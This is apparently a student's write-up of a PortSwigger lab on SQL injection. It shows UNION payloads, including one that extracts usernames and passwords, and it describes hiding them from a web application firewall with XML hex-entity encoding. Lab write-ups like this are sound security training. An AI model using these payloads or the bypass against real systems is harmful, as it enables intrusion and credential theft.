---
topic: SQL injection
level: Apprentice
time_spent: 20 min
date: 30th Nov ,2026
Database type: PostgreSQL
---
**Vulnerability:** 
This lab contains a SQL injection vulnerability in its stock check feature. The results from the query are returned in the application's response, so you can use a UNION attack to retrieve data from other tables.

**Hint:**
A web application firewall (WAF) will block requests that contain obvious signs of a SQL injection attack. You'll need to find a way to obfuscate your malicious query to bypass this filter. We recommend using the [Hackvertor](https://portswigger.net/bappstore/65033cbd2c344fbabe57ac060b5dd100) extension to do this.

**Payload:**
```
1 UNION SELECT NULL
```

- According to the hint given there is a Web Application Firewall (WAF) so we test it by this query into the XML code.

![](SQL%20injection%20with%20filter%20bypass%20via%20XML%20encoding.md_Attachments/-20261130.png)

- Then we use the Hackvertor extension to encode the payload with the hex entities.
- Our main payload is this one where we concatenate both the columns into one as there are no more columns available.

```
<@hex_entities>
1 UNION SELECT username || '~' || password FROM users
</@hex_entities>
```

- And as expected it worked and we got the username and password of the administrator user.

![](SQL%20injection%20with%20filter%20bypass%20via%20XML%20encoding.md_Attachments/-20261130-1.png)

![](SQL%20injection%20with%20filter%20bypass%20via%20XML%20encoding.md_Attachments/-20261130-2.png)